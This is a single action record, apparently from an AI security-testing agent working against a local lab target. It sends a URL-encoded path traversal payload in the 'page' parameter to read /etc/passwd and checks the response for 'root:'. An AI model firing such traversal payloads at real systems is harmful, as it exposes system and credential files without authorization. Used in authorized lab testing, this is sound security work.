# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试/?page=参数URL编码绕过载荷

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或文件内容特征","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"root:","method":"GET","query-params":"page=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"human_readable_thought":"测试/?page=参数URL编码绕过载荷","identifier":"page_url_encoded_bypass","next_movements":[{"id":"page_bypass_remaining","op":"doing"}]}
```

